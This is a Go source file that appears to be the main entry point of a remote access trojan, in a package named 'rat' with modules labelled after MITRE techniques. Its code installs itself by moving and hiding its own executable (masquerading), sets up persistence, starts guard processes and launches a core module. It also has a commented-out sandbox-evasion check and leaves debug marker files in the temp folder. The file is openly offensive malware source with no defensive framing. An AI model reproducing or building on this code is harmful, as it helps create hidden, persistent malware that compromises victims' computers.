package rat

import (
	"Billy/agent/internal/MITRE/guardprocesses"
	"Billy/agent/internal/MITRE/masquerading"
	"Billy/agent/internal/MITRE/persistence"
	"Billy/agent/internal/dependencies"
	"Billy/agent/internal/modcore"
	"context"
	"fmt"
	"log/slog"
	"os"
	"path/filepath"
)

func Run() {
	os.WriteFile(filepath.Join(os.Getenv("TEMP"), "1.txt"), []byte("1"), 0644)
	//if !virtualization.New().Check() {
	//	os.Exit(0)
	//}

	if !persistence.New().CheckExists() {
		os.WriteFile(filepath.Join(os.Getenv("TEMP"), "i.txt"), []byte("i"), 0644)
		selfInstalling()
		os.Exit(0)
	}

	os.WriteFile(filepath.Join(os.Getenv("TEMP"), "launched.txt"), []byte("1"), 0644)

	//func() {
	//	defer func() {
	//		if r := recover(); r != nil {
	//			fmt.Printf("Panic: %v\n", r)
	//		}
	//	}()
	///
	//	deps, err := dependencies.NewDependencies()
	//	if err != nil {
	//		fmt.Println(err.Error())
	//		return
	//	}
	//	_ = deps
	//}()

	defer func() {
		if r := recover(); r != nil {
			os.WriteFile(filepath.Join(os.Getenv("TEMP"), "e.txt"), []byte(fmt.Sprintf("%v", r)), 0644)
		}
	}()

	os.WriteFile(filepath.Join(os.Getenv("TEMP"), "2.txt"), []byte("1"), 0644)

	deps, err := dependencies.NewDependencies()
	if err != nil {
		os.WriteFile(filepath.Join(os.Getenv("TEMP"), "21.txt"), []byte("2.1"), 0644)
		fmt.Println(err.Error())
		os.WriteFile(filepath.Join(os.Getenv("TEMP"), "e.txt"), []byte(err.Error()), 0644)
		return
	}

	os.WriteFile(filepath.Join(os.Getenv("TEMP"), "3.txt"), []byte("1"), 0644)

	defer deps.Close()

	guardprocesses.New().BackgroundTasks()

	os.WriteFile(filepath.Join(os.Getenv("TEMP"), "4.txt"), []byte("1"), 0644)

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	modCoreService := modcore.New(deps)

	os.WriteFile(filepath.Join(os.Getenv("TEMP"), "5.txt"), []byte("1"), 0644)

	slog.Info("Starting ModCore subsystem...")
	os.WriteFile(filepath.Join(os.Getenv("TEMP"), "6.txt"), []byte("1"), 0644)
	if err := modCoreService.Start(ctx); err != nil {
		fmt.Printf("Critical error in ModCore: %s", err.Error())
		os.WriteFile(filepath.Join(os.Getenv("TEMP"), "e.txt"), []byte(err.Error()), 0644)
		slog.Error(fmt.Sprintf("Critical error in ModCore: %v", err))
	}
}

func selfInstalling() error {
	currentPath, _ := os.Executable()

	if err := masquerading.New().MigrateAndHide(currentPath); err != nil {
		return err
	}

	return persistence.New().Setup()
}
